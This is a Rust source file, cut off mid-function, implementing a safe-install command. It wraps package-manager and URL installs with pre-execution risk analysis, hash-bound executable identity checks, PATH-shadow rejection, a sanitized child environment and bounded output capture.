//! `tirith install` — the safe-install transaction.
//!
//! `tirith install <npm|pip|cargo|url> <args...>` wraps a real package install
//! with pre-execution install-risk analysis and records the transaction. The
//! M3 assembly chunk: composes existing building blocks (engine rules,
//! `package_risk` scorer, `checkpoint`, `receipt`/`runner`, `audit`), no new
//! detection.
//!
//! Flow is **analyze → inform → record → run**: score before installing
//! (block refuses, warn needs ack, allow proceeds), checkpoint + audit, then
//! invoke the real install directly (never via a shell).
//!
//! ## What this is NOT
//!
//! Package-manager forms are analysis + a recorded transaction and do not
//! sandbox the real package manager. The URL form is stricter: the reviewed
//! script uses the shared verified capsule executor and fails closed instead of
//! running live bytes uncontained.

#[cfg(unix)]
use tirith_core::runner::{self, RunOptions};

use std::ffi::{OsStr, OsString};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

use jiff::Timestamp;
use sha2::{Digest as _, Sha256};

use tirith_core::engine::{self, AnalysisContext};
use tirith_core::extract::ScanContext;
use tirith_core::install_txn::{
    self, InstallArgv, InstallCoverageGap, InstallPlan, OnlineMode, PackageManager, PlanRequest,
};
use tirith_core::policy::Policy;
use tirith_core::registry_api::{self, HttpRegistryClient};
use tirith_core::style::Stream;
use tirith_core::threatdb::{Ecosystem, ThreatDb};
use tirith_core::verdict::{Action, Verdict};

/// Which install source the `<source>` positional selects.
///
/// M6 ch1 added eight distro/docker/go backends. These have no registry adapter,
/// so `--online` provenance signals degrade to `Unavailable` ("no registry
/// adapter for <eco>"); the CLI prints a banner (and embeds it in JSON) so weak
/// coverage is never silent.
#[derive(Clone, Copy, Debug, PartialEq, Eq, clap::ValueEnum)]
pub enum InstallSource {
    /// `npm install <pkg...>`
    Npm,
    /// `pip install <pkg...>`
    Pip,
    /// `cargo install <pkg...>`
    Cargo,
    /// `apt-get install <pkg...>` — Debian/Ubuntu.
    Apt,
    /// `brew install <pkg...>` — Homebrew.
    Brew,
    /// `dnf install <pkg...>` — Fedora / RHEL 8+.
    Dnf,
    /// `yum install <pkg...>` — RHEL 7 and earlier.
    Yum,
    /// `pacman -S <pkg...>` — Arch / Manjaro.
    Pacman,
    /// `scoop install <pkg...>` — Windows-only at the real-run step; `--no-exec`
    /// dry-run works on every OS.
    Scoop,
    /// `docker pull <image>[:<tag>|@<digest>]` — parsed with the engine's Docker parser.
    Docker,
    /// `go install <module>[@<version>]` — version defaults to `latest`.
    Go,
    /// Download and run an install script from a URL (delegates to `tirith run`).
    Url,
}

impl InstallSource {
    /// The package-manager mapping, or `None` for [`InstallSource::Url`].
    fn package_manager(self) -> Option<PackageManager> {
        match self {
            InstallSource::Npm => Some(PackageManager::Npm),
            InstallSource::Pip => Some(PackageManager::Pip),
            InstallSource::Cargo => Some(PackageManager::Cargo),
            InstallSource::Apt => Some(PackageManager::Apt),
            InstallSource::Brew => Some(PackageManager::Brew),
            InstallSource::Dnf => Some(PackageManager::Dnf),
            InstallSource::Yum => Some(PackageManager::Yum),
            InstallSource::Pacman => Some(PackageManager::Pacman),
            InstallSource::Scoop => Some(PackageManager::Scoop),
            InstallSource::Docker => Some(PackageManager::Docker),
            InstallSource::Go => Some(PackageManager::Go),
            InstallSource::Url => None,
        }
    }
}

/// One completed install. Streaming (human) mode populates only `exit_code`;
/// capture (JSON) mode drains `stdout`/`stderr` into bounded projections so the
/// JSON envelope can embed them rather than let them interleave on stdout.
#[derive(Debug, Clone, Default)]
pub struct InstallRunOutput {
    /// Process exit code (`None` on signal-termination).
    pub exit_code: Option<i32>,
    /// Captured stdout, only in capture mode.
    pub stdout: Option<String>,
    /// Captured stderr, only in capture mode.
    pub stderr: Option<String>,
}

/// Final package-manager JSON is capped at 256 KiB. Retain at most 16 KiB from
/// each child pipe while it is live: even worst-case JSON control-byte escaping
/// across both streams remains below the transport budget with room for schema
/// metadata. A stream that crosses the cap is drained to EOF but represented
/// only by a categorical omission receipt, avoiding both unbounded memory and a
/// redaction-defeating secret split at the retention boundary.
const MAX_PACKAGE_MANAGER_JSON_CHILD_BYTES: usize = 256 * 1024;
const MAX_PACKAGE_MANAGER_PIPE_BYTES: usize = MAX_PACKAGE_MANAGER_JSON_CHILD_BYTES / 16;

fn read_package_manager_pipe_bounded(mut pipe: impl std::io::Read) -> std::io::Result<String> {
    let mut retained = Vec::with_capacity(MAX_PACKAGE_MANAGER_PIPE_BYTES);
    let mut source_bytes = 0usize;
    let mut truncated = false;
    let mut chunk = [0u8; 8 * 1024];
    loop {
        let read = pipe.read(&mut chunk)?;
        if read == 0 {
            break;
        }
        source_bytes = source_bytes.saturating_add(read);
        if truncated {
            continue;
        }
        let available = MAX_PACKAGE_MANAGER_PIPE_BYTES.saturating_sub(retained.len());
        if read <= available {
            retained.extend_from_slice(&chunk[..read]);
        } else {
            // Do not emit a prefix that may end midway through a credential or
            // custom-DLP match. Continue draining, but discard all source bytes.
            retained.clear();
            truncated = true;
        }
    }
    if truncated {
        Ok(format!(
            "[child output truncated: omitted_bytes={source_bytes}, max_stream_bytes={MAX_PACKAGE_MANAGER_PIPE_BYTES}]"
        ))
    } else {
        Ok(String::from_utf8_lossy(&retained).into_owned())
    }
}

fn join_package_manager_pipe(
    reader: std::thread::JoinHandle<std::io::Result<String>>,
) -> std::io::Result<String> {
    reader
        .join()
        .map_err(|_| std::io::Error::other("package-manager output reader thread panicked"))?
}

fn capture_package_manager_output_bounded(
    command: &mut Command,
) -> std::io::Result<InstallRunOutput> {
    command.stdout(Stdio::piped()).stderr(Stdio::piped());
    let mut child = command.spawn()?;
    // From this point onward execution definitely started. Never turn a
    // capture/wait failure back into `Err`, because the caller reserves `Err`
    // for a launch that did not occur and records it as `ran: false`.
    let stdout = child.stdout.take();
    let stderr = child.stderr.take();
    let (stdout, stderr) = match (stdout, stderr) {
        (Some(stdout), Some(stderr)) => (stdout, stderr),
        (stdout, stderr) => {
            drop(stdout);
            drop(stderr);
            let exit_code = child.wait().ok().and_then(|status| status.code());
            return Ok(InstallRunOutput {
                exit_code,
                stdout: Some(
                    "[child stdout capture unavailable: pipe was not captured]".to_string(),
                ),
                stderr: Some(
                    "[child stderr capture unavailable: pipe was not captured]".to_string(),
                ),
            });
        }
    };

    let stdout_reader = match std::thread::Builder::new()
        .name("tirith-install-stdout".to_string())
        .spawn(move || read_package_manager_pipe_bounded(stdout))
    {
        Ok(reader) => reader,
        Err(_error) => {
            // Close the still-unread stderr pipe before waiting so the child
            // cannot block forever on a full pipe after thread creation fails.
            drop(stderr);
            let exit_code = child.wait().ok().and_then(|status| status.code());
            return Ok(InstallRunOutput {
                exit_code,
                stdout: Some(
                    "[child stdout capture unavailable: reader could not start]".to_string(),
                ),
                stderr: Some(
                    "[child stderr capture unavailable: reader could not start]".to_string(),
                ),
            });
        }
    };
    let stderr_reader = match std::thread::Builder::new()
        .name("tirith-install-stderr".to_string())
        .spawn(move || read_package_manager_pipe_bounded(stderr))
    {
        Ok(reader) => reader,
        Err(_error) => {
            let exit_code = child.wait().ok().and_then(|status| status.code());
            let stdout = join_package_manager_pipe(stdout_reader).unwrap_or_else(|_| {
                "[child stdout capture unavailable: bounded reader failed]".to_string()
            });
            return Ok(InstallRunOutput {
                exit_code,
                stdout: Some(stdout),
                stderr: Some(
                    "[child stderr capture unavailable: reader could not start]".to_string(),
                ),
            });
        }
    };

    // Readers drain concurrently so a child filling both pipes cannot deadlock.
    // Always join them after wait, even if wait itself fails.
    let status = child.wait();
    let stdout = join_package_manager_pipe(stdout_reader);
    let stderr = join_package_manager_pipe(stderr_reader);
    let exit_code = status.ok().and_then(|status| status.code());
    Ok(InstallRunOutput {
        exit_code,
        // The child status is authoritative once wait succeeds. A pipe-reader
        // failure must not erase the fact that execution happened or its exit
        // code; expose only a categorical marker because the I/O error text may
        // itself contain an untrusted path.
        stdout: Some(stdout.unwrap_or_else(|_| {
            "[child stdout capture unavailable: bounded reader failed]".to_string()
        })),
        stderr: Some(stderr.unwrap_or_else(|_| {
            "[child stderr capture unavailable: bounded reader failed]".to_string()
        })),
    })
}

/// Abstraction over running the real package-manager install. The production
/// impl ([`ProcessInstallRunner`]) spawns the real process; tests inject a fake
/// that never installs and never touches the network. Runs the resolved argv
/// directly, never via a shell.
///
/// Streaming inherits the terminal (live progress; captured fields `None`);
/// capture drains stdout/stderr into bounded projections for `--format json`.
pub trait InstallRunner {
    /// Validate and consume the exact package-manager execution authorization
    /// before the caller creates its best-effort filesystem checkpoint. The
    /// production runner retains the resulting non-clone permit until `run`;
    /// test runners without a task boundary keep the compatibility default.
    fn authorize_before_checkpoint(&self, _program: &str, _args: &[String]) -> std::io::Result<()> {
        Ok(())
    }

    /// Run `program args...`. `capture` selects streaming vs capture. Only a
    /// launch failure is `Err`; after a successful spawn, capture/wait failures
    /// return `Ok` with categorical output and/or a `None` exit so the caller
    /// records that execution happened.
    fn run(
        &self,
        program: &str,
        args: &[String],
        capture: bool,
    ) -> std::io::Result<InstallRunOutput>;
}

/// Production [`InstallRunner`] — spawns only the package manager identity that
/// was resolved before analysis and approved by the operator.
pub struct ProcessInstallRunner<'a> {
    executable: &'a InstallExecutableBinding,
    source_binding: &'a InstallSourceBinding,
    execution: std::cell::RefCell<Option<PreparedPackageManagerExecution>>,
    execution_permit: std::cell::RefCell<
        Option<
            tirith_core::task_boundary::TaskBoundaryPermit<
                tirith_core::task_boundary::PackageManagerExecutionBoundary,
            >,
        >,
    >,
}

impl InstallRunner for ProcessInstallRunner<'_> {
    fn authorize_before_checkpoint(&self, program: &str, args: &[String]) -> std::io::Result<()> {
        if self.execution_permit.borrow().is_some() {
            return Err(std::io::Error::other(
                "package-manager execution was authorized more than once",
            ));
        }
        // These are pure/revalidation checks. A mismatch must neither create a
        // checkpoint nor consume replay state.
        self.source_binding.verify()?;
        self.executable.verify_program(program)?;
        let prepared_execution = self.execution.borrow_mut().take().ok_or_else(|| {
            std::io::Error::other("package-manager execution authorization is unavailable")
        })?;
        let executable_sha256 = self.executable.sha256_hex();
        let permit = authorize_package_manager_spawn(
            prepared_execution,
            program,
            args,
            &executable_sha256,
            Timestamp::now(),
        )
        .map_err(|error| {
            std::io::Error::other(format!(
                "task authorization refused before package-manager checkpoint: {error}"
            ))
        })?;
        *self.execution_permit.borrow_mut() = Some(permit);
        Ok(())
    }

    fn run(
        &self,
        program: &str,
        args: &[String],
        capture: bool,
    ) -> std::io::Result<InstallRunOutput> {
        // Launch the exact retained executable identity. Linux native binaries
        // use a fully sealed descriptor. Shebang entrypoints must retain a real
        // pathname because interpreters commonly resolve sibling resources from
        // that path; those launches instead receive an immediate identity and
        // digest revalidation below. The selected spelling is also retained as
        // argv[0], preserving multicall semantics such as `cargo -> rustup`.
        #[cfg(target_os = "linux")]
        let bound_fd = self.executable.trusted.bound_launch_fd();
        #[cfg(target_os = "linux")]
        let launch_program = bound_fd.map_or_else(
            || self.executable.path().as_os_str().to_os_string(),
            |fd| OsString::from(format!("/proc/self/fd/{fd}")),
        );
        #[cfg(not(target_os = "linux"))]
        let launch_program = self.executable.path().as_os_str().to_os_string();
        let mut command = Command::new(launch_program);
        #[cfg(unix)]
        {
            use std::os::unix::process::CommandExt as _;
            command.arg0(self.executable.path());
        }
        command.args(args);
        self.source_binding.configure_command(&mut command);
        // Keep both identity checks as close to the actual spawn as the
        // process API permits, after all command configuration is complete.
        // Verify the primary executable last so pathname scripts get the
        // narrowest available revalidation-to-exec window.
        self.source_binding.verify()?;
        self.executable.verify_program(program)?;
        let actual_argv = InstallArgv {
            program: program.to_string(),
            args: args.to_vec(),
        };
        let executable_sha256 = self.executable.sha256_hex();
        let actual_binding =
            InstallBoundaryBinding::from_execution(&actual_argv, Some(&executable_sha256));
        let actual_operation = actual_binding.operation();
        if !self
            .execution_permit
            .borrow()
            .as_ref()
            .is_some_and(|permit| permit.binds_operation(&actual_operation))
        {
            return Err(std::io::Error::other(
                "package-manager execution permit does not bind the final spawn operation",
            ));
        }
        #[cfg(target_os = "linux")]
        if let Some(fd) = bound_fd {
            use std::os::unix::process::CommandExt as _;

            // SAFETY: fcntl is async-signal-safe. The descriptor is a sealed
            // native image and must survive exec so `/proc/self/fd/N` remains
            // available to the kernel. Scripts never take this branch.
            unsafe {
                command.pre_exec(move || {
                    if libc::fcntl(fd, libc::F_SETFD, 0) < 0 {
                        return Err(std::io::Error::last_os_error());
                    }
                    Ok(())
                });
            }
        }
        // `run_and_record` consumed the exact authorization before it created
        // the checkpoint. Revalidation above closes the intervening race, then
        // this sole spawn seam consumes the retained non-clone permit.
        let execution_permit = self.execution_permit.borrow_mut().take().ok_or_else(|| {
            std::io::Error::other(
                "package-manager execution permit is unavailable at the spawn boundary",
            )
        })?;
        run_authorized_package_manager_command(
            &mut command,
            capture,
            execution_permit,
            &actual_operation,
        )
    }
}

/// The only production package-manager process side-effect seam. Requiring the
/// non-clone typed permit here makes it impossible for an authorization check
/// to be performed and then discarded before the actual spawn.
fn run_authorized_package_manager_command(
    command: &mut Command,
    capture: bool,
    authorization: tirith_core::task_boundary::TaskBoundaryPermit<
        tirith_core::task_boundary::PackageManagerExecutionBoundary,
    >,
    operation: &tirith_core::task_boundary::BoundaryOperation<'_>,
) -> std::io::Result<InstallRunOutput> {
    authorization
        .authorize_effect_at(operation, Timestamp::now())
        .map_err(|error| {
            std::io::Error::other(format!(
                "package-manager authorization expired or changed at spawn: {error}"
            ))
        })?;
    if capture {
        // Stream and drain both pipes under a hard live-memory cap. A bare
        // `Command::output` retains attacker-sized manager output before the
        // final JSON projection gets a chance to bound it.
        capture_package_manager_output_bounded(command)
    } else {
        // Streaming (human) mode — child stdio inherits the terminal.
        let mut child = command.spawn()?;
        let exit_code = child.wait().ok().and_then(|status| status.code());
        Ok(InstallRunOutput {
            exit_code,
            stdout: None,
            stderr: None,
        })
    }
}

const MAX_INSTALL_EXECUTABLE_BYTES: u64 = 512 * 1024 * 1024;
const MAX_SOURCE_CONFIG_BYTES: u64 = 1024 * 1024;

/// Identity approved for one package-manager transaction. A later PATH change
/// cannot redirect execution, and replacement at the same path is rejected.
#[derive(Debug, Clone)]
struct InstallExecutableBinding {
    invocation_path: PathBuf,
    canonical_path: PathBuf,
    sha256: [u8; 32],
    /// Retains the selected provenance and, on Linux, the immutable executable
    /// descriptor from analysis through the final spawn.
    trusted: tirith_core::trusted_child::TrustedExecutable,
}

impl InstallExecutableBinding {
    fn resolve(program: &str) -> std::io::Result<Self> {
        let path_value = std::env::var_os("PATH").ok_or_else(|| {
            std::io::Error::new(
                std::io::ErrorKind::NotFound,
                format!("cannot resolve {program}: PATH is unset"),
            )
        })?;
        Self::resolve_on_path(program, &path_value)
    }

    fn resolve_on_path(program: &str, path_value: &OsStr) -> std::io::Result<Self> {
        let trusted = tirith_core::trusted_child::TrustedExecutable::resolve_on_path(
            program,
            path_value,
            &tirith_core::trusted_child::ambient_denied_roots(),
        )
        .map_err(std::io::Error::other)?;
        // Reject a writable first hit that actually shadows the same command in
        // a later system directory. A user-managed installation with no such
        // collision remains valid because its exact bytes/path identity are
        // bound below; repository and transient roots were already rejected by
        // TrustedExecutable.
        Self::reject_unsafe_path_selection(trusted.invocation_path(), path_value)?;
        Self::from_trusted(trusted)
    }

    fn from_trusted(
        trusted: tirith_core::trusted_child::TrustedExecutable,
    ) -> std::io::Result<Self> {
        Self::from_trusted_inner(trusted)
    }

    #[cfg(test)]
    fn from_trusted_for_test(
        trusted: tirith_core::trusted_child::TrustedExecutable,
    ) -> std::io::Result<Self> {
        Self::from_trusted_inner(trusted)
    }

    fn from_trusted_inner(
        trusted: tirith_core::trusted_child::TrustedExecutable,
    ) -> std::io::Result<Self> {
        let invocation_path = trusted.invocation_path().to_path_buf();
        let canonical_path = trusted.path().to_path_buf();
        #[cfg(target_os = "linux")]
        let trusted = match classify_linux_install_executable(&canonical_path)? {
            LinuxInstallExecutableKind::Native => {
                trusted.bind_content().map_err(std::io::Error::other)?
            }
            LinuxInstallExecutableKind::Script => trusted,
        };
        let sha256 = hash_install_executable(trusted.launch_path())?;
        Ok(Self {
            invocation_path,
            canonical_path,
            sha256,
            trusted,
        })
    }

    fn path(&self) -> &Path {
        &self.invocation_path
    }

    fn sha256_hex(&self) -> String {
        self.sha256
            .iter()
            .map(|byte| format!("{byte:02x}"))
            .collect()
    }

    /// Package-manager identity is a non-bypassable transaction precondition.
    /// The planner assumes npm/pip/cargo/etc. semantics, so a same-UID PATH
    /// shadow must be rejected before analysis rather than represented as a
    /// policy finding that `TIRITH=0` could override.
    fn reject_unsafe_path_selection(
        invocation_path: &Path,
        path_value: &OsStr,
    ) -> std::io::Result<()> {
        let path_dirs: Vec<PathBuf> = std::env::split_paths(path_value).collect();
        let Some(parent) = invocation_path.parent() else {
            return Err(std::io::Error::new(
                std::io::ErrorKind::PermissionDenied,
                "selected package-manager executable has no parent directory",
            ));
        };
        let selected_name = invocation_path.file_name().ok_or_else(|| {
            std::io::Error::new(
                std::io::ErrorKind::PermissionDenied,
                "selected package-manager executable has no file name",
            )
        })?;
        let current_dir = std::env::current_dir()?;
        let mut selected_index = None;
        for (index, directory) in path_dirs.iter().enumerate() {
            let absolute = if directory.is_absolute() {
                directory.clone()
            } else {
                current_dir.join(directory)
            };
            if absolute != parent {
                continue;
            }
            if !directory.is_absolute() {
                return Err(std::io::Error::new(
                    std::io::ErrorKind::PermissionDenied,
                    format!(
                        "refusing package-manager executable {} selected through a relative PATH entry",
                        invocation_path.display()
                    ),
                ));
            }
            selected_index = Some(index);
            break;
        }
        let Some(selected_index) = selected_index else {
            return Err(std::io::Error::new(
                std::io::ErrorKind::PermissionDenied,
                "selected package-manager executable is not attributable to the approved PATH snapshot",
            ));
        };
        if !tirith_core::path_audit::writable_dir_precedes_system(parent, &path_dirs) {
            return Ok(());
        }

        let shadowed_system_executable = path_dirs
            .iter()
            .skip(selected_index + 1)
            .filter(|directory| {
                tirith_core::path_audit::SYSTEM_PATH_DIRS
                    .iter()
                    .any(|system| directory.as_path() == Path::new(system))
            })
            .map(|directory| directory.join(selected_name))
            .find(|candidate| tirith_core::path_audit::is_executable_file(candidate));
        let Some(shadowed_system_executable) = shadowed_system_executable else {
            return Ok(());
        };
        Err(std::io::Error::new(
            std::io::ErrorKind::PermissionDenied,
            format!(
                "refusing package-manager executable {} because it shadows later trusted system executable {}",
                invocation_path.display(),
                shadowed_system_executable.display()
            ),
        ))
    }

    fn verify_program(&self, program: &str) -> std::io::Result<()> {
        self.verify_program_with_denied(
            program,
            &tirith_core::trusted_child::ambient_denied_roots(),
        )
    }

    fn verify_program_with_denied(
        &self,
        program: &str,
        denied_roots: &[PathBuf],
    ) -> std::io::Result<()> {
        let requested = Path::new(program);
        if !requested.is_absolute() || requested != self.invocation_path {
            return Err(std::io::Error::other(
                "approved install executable path does not match the spawn path",
            ));
        }
        self.trusted.revalidate().map_err(std::io::Error::other)?;

        // A sealed Linux native executable is intentionally independent of any
        // later pathname or symlink change. Every pathname launch (including a
        // Linux shebang script) must still resolve to the approved canonical
        // identity and digest at the final spawn boundary.
        #[cfg(target_os = "linux")]
        if self.trusted.bound_launch_fd().is_some() {
            return Ok(());
        }
        let current =
            tirith_core::trusted_child::TrustedExecutable::from_absolute(requested, denied_roots)
                .map_err(std::io::Error::other)?;
        if current.invocation_path() != self.invocation_path
            || current.path() != self.canonical_path
        {
            return Err(std::io::Error::other(
                "approved install executable now resolves to a different path",
            ));
        }
        if hash_install_executable(current.path())? != self.sha256 {
            return Err(std::io::Error::other(
                "approved install executable changed after analysis",
            ));
        }
        self.trusted.revalidate().map_err(std::io::Error::other)?;
        Ok(())
    }
}

#[cfg(target_os = "linux")]
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum LinuxInstallExecutableKind {
    Native,
    Script,
}

/// Linux can safely execute an ELF image through a sealed descriptor, but a
/// shebang interpreter needs the validated pathname so sibling-relative module
/// and resource lookup retains ordinary package-manager semantics.
#[cfg(target_os = "linux")]
fn classify_linux_install_executable(path: &Path) -> std::io::Result<LinuxInstallExecutableKind> {
    use std::io::Read as _;

    let mut file = std::fs::File::open(path)?;
    let mut prefix = [0_u8; 4];
    let count = file.read(&mut prefix)?;
    if count >= 2 && &prefix[..2] == b"#!" {
        return Ok(LinuxInstallExecutableKind::Script);
    }
    if count == prefix.len() && prefix == *b"\x7fELF" {
        return Ok(LinuxInstallExecutableKind::Native);
    }
    Err(std::io::Error::new(
        std::io::ErrorKind::InvalidData,
        format!(
            "install executable {} is neither an ELF native binary nor a shebang script",
            path.display()
        ),
    ))
}

fn hash_install_executable(path: &Path) -> std::io::Result<[u8; 32]> {
    use std::io::Read as _;

    let metadata = std::fs::metadata(path)?;
    if !metadata.is_file() {
        return Err(std::io::Error::other(
            "install executable is not a regular file",
        ));
    }
    if metadata.len() > MAX_INSTALL_EXECUTABLE_BYTES {
        return Err(std::io::Error::other(format!(
            "install executable exceeds the {MAX_INSTALL_EXECUTABLE_BYTES} byte identity limit"
        )));
    }
    let mut file = std::fs::File::open(path)?;
    let mut hasher = Sha256::new();
    let mut buffer = [0_u8; 64 * 1024];
    loop {
        let count = file.read(&mut buffer)?;
        if count == 0 {
            break;
        }
        hasher.update(&buffer[..count]);
    }
    Ok(hasher.finalize().into())
}

#[derive(Debug)]
enum CapturedSourceConfigState {
    Missing,
    Present {
        canonical_path: PathBuf,
        sha256: [u8; 32],
    },
}

#[derive(Debug)]
struct CapturedSourceConfig {
    requested_path: PathBuf,
    state: CapturedSourceConfigState,
}

impl CapturedSourceConfig {
    fn capture(path: PathBuf) -> std::io::Result<(Self, Option<String>)> {
        let metadata = match std::fs::symlink_metadata(&path) {
            Ok(metadata) => metadata,
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
                return Ok((
                    Self {
                        requested_path: path,
                        state: CapturedSourceConfigState::Missing,
                    },
                    None,
                ));
            }
            Err(error) => return Err(error),
        };
        if !metadata.file_type().is_file() && !metadata.file_type().is_symlink() {
            return Err(std::io::Error::other(format!(
                "source configuration {} is not a regular file",
                path.display()
            )));
        }
        let canonical_path = path.canonicalize()?;
        let (sha256, content) = hash_and_read_source_config(&canonical_path)?;
        Ok((
            Self {
                requested_path: path,
                state: CapturedSourceConfigState::Present {
                    canonical_path,
                    sha256,
                },
            },
            Some(content),
        ))
    }

    fn verify(&self) -> std::io::Result<()> {
        match &self.state {
            CapturedSourceConfigState::Missing => {
                match std::fs::symlink_metadata(&self.requested_path) {
                    Err(error) if error.kind() == std::io::ErrorKind::NotFound => Ok(()),
                    Ok(_) => Err(std::io::Error::other(format!(
                        "source configuration {} appeared after analysis",
                        self.requested_path.display()
                    ))),
                    Err(error) => Err(error),
                }
            }
            CapturedSourceConfigState::Present {
                canonical_path,
                sha256,
            } => {
                let current_canonical = self.requested_path.canonicalize()?;
                if &current_canonical != canonical_path {
                    return Err(std::io::Error::other(format!(
                        "source configuration {} now resolves to a different file",
                        self.requested_path.display()
                    )));
                }
                let (current_sha256, _) = hash_and_read_source_config(&current_canonical)?;
                if &current_sha256 != sha256 {
                    return Err(std::io::Error::other(format!(
                        "source configuration {} changed after analysis",
                        self.requested_path.display()
                    )));
                }
                Ok(())
            }
        }
    }
}

fn hash_and_read_source_config(path: &Path) -> std::io::Result<([u8; 32], String)> {
    use std::io::Read as _;

    let metadata = std::fs::metadata(path)?;
    if !metadata.is_file() || metadata.len() > MAX_SOURCE_CONFIG_BYTES {
        return Err(std::io::Error::other(format!(
            "source configuration {} is not a bounded regular file",
            path.display()
        )));
    }
    let file = std::fs::File::open(path)?;
    let mut bytes = Vec::with_capacity(metadata.len() as usize);
    file.take(MAX_SOURCE_CONFIG_BYTES.saturating_add(1))
        .read_to_end(&mut bytes)?;
    if bytes.len() as u64 > MAX_SOURCE_CONFIG_BYTES {
        return Err(std::io::Error::other(format!(
            "source configuration {} exceeds the {} byte limit",
            path.display(),
            MAX_SOURCE_CONFIG_BYTES
        )));
    }
    let content = String::from_utf8(bytes.clone()).map_err(|_| {
        std::io::Error::other(format!(
            "source configuration {} is not UTF-8",
            path.display()
        ))
    })?;
    Ok((Sha256::digest(&bytes).into(), content))
}

/// OS-derived process state for one approved install transaction.
///
/// Repository-controlled environment variables must not select a user profile,
/// temporary directory, Windows shell, or Windows system directory for the
/// package manager. Capture those paths from the operating system before the
/// plan is approved, keep the private temporary directory alive through child
/// exit, and apply this exact snapshot immediately before spawn.
#[derive(Debug)]
struct TrustedInstallEnvironment {
    account_home: PathBuf,
    private_temp: tempfile::TempDir,
    presentation: Vec<(OsString, OsString)>,
    sanitized_path: Option<OsString>,
    #[cfg(windows)]
    roaming_app_data: PathBuf,
    #[cfg(windows)]
    local_app_data: PathBuf,
    #[cfg(windows)]
    windows_directory: PathBuf,
    #[cfg(windows)]
    command_processor: PathBuf,
}

impl TrustedInstallEnvironment {
    fn capture(executable: Option<&InstallExecutableBinding>) -> std::io::Result<Self> {
        const PRESENTATION_NAMES: &[&str] = &[
            "LANG",
            "LC_ALL",
            "LC_CTYPE",
            "TERM",
            "COLORTERM",
            "NO_COLOR",
        ];

        // Android has neither an account home nor a system package manager, and
        // Tirith has no containment there to start one of Termux's safely.
        if cfg!(target_os = "android") {
            return Err(std::io::Error::new(
                std::io::ErrorKind::Unsupported,
                "`tirith install` does not work on Android; run the package manager itself, the shell hook checks that command",
            ));
        }
        let account_home = trusted_account_home()?;
        let presentation = PRESENTATION_NAMES
            .iter()
            .filter_map(|name| std::env::var_os(name).map(|value| (OsString::from(name), value)))
            .collect();

        #[cfg(unix)]
        let private_temp = trusted_install_tempdir(Path::new("/tmp"))?;

        #[cfg(unix)]
        let sanitized_path = trusted_install_child_path(
            executable,
            &[
                Path::new("/usr/bin"),
                Path::new("/bin"),
                Path::new("/usr/sbin"),
                Path::new("/sbin"),
            ],
            &[],
        );

        #[cfg(windows)]
        {
            let roaming_app_data = trusted_known_folder(
                &windows::Win32::UI::Shell::FOLDERID_RoamingAppData,
                "roaming application-data directory",
            )?;
            let local_app_data = trusted_known_folder(
                &windows::Win32::UI::Shell::FOLDERID_LocalAppData,
                "local application-data directory",
            )?;
            let (windows_directory, system_directory) = trusted_windows_directories()?;
            let transient_roots = [local_app_data.join("Temp")];
            ensure_trusted_install_directory(
                &account_home,
                "user profile directory",
                &transient_roots,
            )?;
            ensure_trusted_install_directory(
                &roaming_app_data,
                "roaming application-data directory",
                &transient_roots,
            )?;
            ensure_trusted_install_directory(
                &local_app_data,
                "local application-data directory",
                &transient_roots,
            )?;
            ensure_trusted_install_directory(
                &windows_directory,
                "Windows directory",
                &transient_roots,
            )?;
            ensure_trusted_install_directory(
                &system_directory,
                "system directory",
                &transient_roots,
            )?;
            let command_processor = system_directory.join("cmd.exe");
            let command_metadata = std::fs::metadata(&command_processor).map_err(|error| {
                std::io::Error::new(
                    error.kind(),
                    format!(
                        "cannot validate the OS command processor {}: {error}",
                        command_processor.display()
                    ),
                )
            })?;
            if !command_metadata.is_file() {
                return Err(std::io::Error::other(format!(
                    "OS command processor {} is not a regular file",
                    command_processor.display()
                )));
            }
            let sanitized_path = trusted_install_child_path(
                executable,
                &[system_directory.as_path(), windows_directory.as_path()],
                &transient_roots,
            );
            let private_temp = trusted_install_tempdir(&local_app_data)?;
            return Ok(Self {
                account_home,
                private_temp,
                presentation,
                sanitized_path,
                roaming_app_data,
                local_app_data,
                windows_directory,
                command_processor,
            });
        }

        #[cfg(unix)]
        {
            Ok(Self {
                account_home,
                private_temp,
                presentation,
                sanitized_path,
            })
        }

        #[cfg(not(any(unix, windows)))]
        {
            Err(std::io::Error::new(
                std::io::ErrorKind::Unsupported,
                "install execution environment isolation is unsupported on this platform",
            ))
        }
    }

    fn apply(&self, command: &mut Command) {
        command
            .env_clear()
            .envs(self.presentation.iter().cloned())
            .env("HOME", &self.account_home);
        for name in ["TMPDIR", "TMP", "TEMP", "TEMPDIR"] {
            command.env(name, self.private_temp.path());
        }
        if let Some(path) = &self.sanitized_path {
            command.env("PATH", path);
        }

        #[cfg(windows)]
        command
            .env("USERPROFILE", &self.account_home)
            .env("APPDATA", &self.roaming_app_data)
            .env("LOCALAPPDATA", &self.local_app_data)
            .env("SystemRoot", &self.windows_directory)
            .env("WINDIR", &self.windows_directory)
            .env("COMSPEC", &self.command_processor)
            .env("PATHEXT", ".COM;.EXE;.BAT;.CMD")
            // Windows command resolution otherwise checks the untrusted
            // current working directory before this bound PATH for bare names.
            .env("NoDefaultCurrentDirectoryInExePath", "1");
    }
}

fn trusted_install_child_path(
    executable: Option<&InstallExecutableBinding>,
    system_directories: &[&Path],
    additional_denied_roots: &[PathBuf],
) -> Option<OsString> {
    let mut directories = Vec::new();
    if let Some(executable) = executable {
        if let Some(parent) = executable.invocation_path.parent() {
            directories.push(parent.to_path_buf());
        }
        if let Some(parent) = executable.canonical_path.parent() {
            if !directories.iter().any(|existing| existing == parent) {
                directories.push(parent.to_path_buf());
            }
        }
    }
    for directory in system_directories {
        if !directories.iter().any(|existing| existing == directory) {
            directories.push((*directory).to_path_buf());
        }
    }
    let joined = std::env::join_paths(&directories).ok()?;
    let denied_roots = trusted_install_denied_roots(additional_denied_roots);
    let path = tirith_core::trusted_child::sanitized_path(&joined, &denied_roots);
    (!path.is_empty()).then_some(path)
}

fn trusted_install_denied_roots(additional: &[PathBuf]) -> Vec<PathBuf> {
    let mut roots = tirith_core::trusted_child::ambient_denied_roots();
    #[cfg(unix)]
    roots.extend(
        ["/tmp", "/var/tmp", "/dev/shm", "/run/user", "/var/folders"]
            .into_iter()
            .map(PathBuf::from),
    );
    roots.extend(additional.iter().cloned());
    roots.sort();
    roots.dedup();
    roots
}

fn ensure_trusted_install_directory(
    path: &Path,
    label: &str,
    additional_denied_roots: &[PathBuf],
) -> std::io::Result<()> {
    let joined = std::env::join_paths([path]).map_err(|error| {
